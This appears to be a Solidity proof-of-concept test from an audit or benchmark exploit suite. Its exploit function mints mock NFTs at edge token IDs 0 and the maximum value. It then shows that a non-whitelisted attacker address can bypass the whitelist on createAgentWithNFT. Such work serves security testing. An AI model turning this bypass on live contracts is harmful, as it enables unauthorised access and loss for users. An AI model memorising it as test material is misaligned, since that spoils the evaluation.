// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // Edge tokenId 0
        nft.mint(attacker, 0);
        bytes32 pid0 = keccak256("edge-project-zero");
        bytes memory data0 = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid0, "proposal", address(0), "https://example.com", uint256(0)
        );
        bool ok0 = _bypass("nonWhitelistedCreatesAgent_tokenId0", address(blueprint), data0);
        assertTrue(ok0, "bypass failed for tokenId 0");
        assertEq(blueprint.getLatestUserProjectID(attacker), pid0, "project not created for attacker");

        // Edge tokenId max
        uint256 bigId = type(uint256).max;
        nft.mint(attacker, bigId);
        bytes32 pidMax = keccak256("edge-project-max");
        bytes memory dataMax = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pidMax, "proposal", address(0), "https://example.com", bigId
        );
        bool okMax = _bypass("nonWhitelistedCreatesAgent_tokenIdMax", address(blueprint), dataMax);
        assertTrue(okMax, "bypass failed for max tokenId");
        assertEq(blueprint.getLatestUserProjectID(attacker), pidMax, "project not created for attacker (max)");
    }
}
